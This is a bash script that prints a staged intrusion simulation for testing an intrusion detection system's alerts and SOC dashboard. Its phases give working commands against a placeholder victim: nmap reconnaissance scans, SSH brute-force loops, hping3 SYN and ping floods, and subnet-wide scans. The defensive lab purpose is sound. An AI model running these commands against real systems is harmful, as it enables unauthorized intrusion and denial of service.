#!/usr/bin/env bash

# multi_stage_intrusion.sh
# ------------------------
# Simulates a sophisticated multi-stage intrusion attempt.
# Demonstrates attack progression and campaign correlation.

cat <<'EOF'
=== Multi-Stage Intrusion Simulation ===

This demo simulates an advanced persistent threat (APT) style attack
with multiple stages over time. Run commands sequentially with pauses.

Replace VICTIM_IP with your victim machine's IP address.

=== Phase 1: Initial Reconnaissance (0-30 seconds) ===

# Network discovery scan
nmap -sn VICTIM_IP/24

# Wait 5 seconds

# Port scan on discovered target
nmap -sS -T4 -p- VICTIM_IP

# Expected: TCP_SYN_SCAN, PORT_SWEEP alerts

=== Phase 2: Service Enumeration (30-60 seconds) ===

# Service version detection
nmap -sV -p 22,80,443 VICTIM_IP

# Wait 5 seconds

# SSH service probing
for i in $(seq 1 15); do
    ssh -o StrictHostKeyChecking=no -o ConnectTimeout=1 root@VICTIM_IP exit 2>/dev/null
    sleep 1
done

# Expected: SSH_BRUTEFORCE alert, campaign correlation begins

=== Phase 3: Exploitation Attempts (60-90 seconds) ===

# Continued SSH brute force with different usernames
for user in root admin user test; do
    for i in $(seq 1 5); do
        ssh -o ConnectTimeout=1 ${user}@VICTIM_IP exit 2>/dev/null
    done
done

# Expected: Escalated SSH_BRUTEFORCE, campaign severity escalation

=== Phase 4: Denial of Service (90-120 seconds) ===

# Launch SYN flood
hping3 -S --flood -p 80 VICTIM_IP &
SYN_PID=$!

# Wait 5 seconds

# Launch ICMP flood simultaneously
ping -f -s 200 VICTIM_IP &
ICMP_PID=$!

# Let attacks run for 10 seconds
sleep 10

# Stop all attacks
kill $SYN_PID $ICMP_PID 2>/dev/null

# Expected: TCP_SYN_FLOOD, ICMP_FLOOD, full campaign detection

=== Phase 5: Multi-Target Scan (120+ seconds) ===

# Scan multiple hosts (if you have multiple VMs)
# This demonstrates multi-target campaign detection
for ip in $(seq 1 10); do
    nmap -sS -T5 -p 22 192.168.56.${ip} 2>/dev/null &
done
wait

# Expected: MULTITARGET_SCAN alert, campaign correlation

=== SOC Dashboard Analysis ===

After running this simulation, check the dashboard:

1. Campaign Detection:
   - Should show ATTACK_CAMPAIGN with multiple alert types
   - Severity escalated to CRITICAL
   - Timeline shows progression

2. Priority Queue:
   - High-priority alerts from the same source IP
   - Score increases with frequency

3. Timeline Visualization:
   - Chronological attack progression
   - Severity color coding

4. Forensic Logs:
   - Check logs/forensic_*.jsonl for structured event data

=== Post-Attack Analysis ===

When you stop the IDS (Ctrl+C), it will generate:
- reports/session_*.txt (human-readable report)
- reports/session_*.csv (metrics)
- reports/session_*.json (structured data with timeline)

These reports include:
- Complete attack timeline
- Campaign analysis
- Severity breakdown
- Source IP ranking
- Response actions (blocked IPs)

EOF
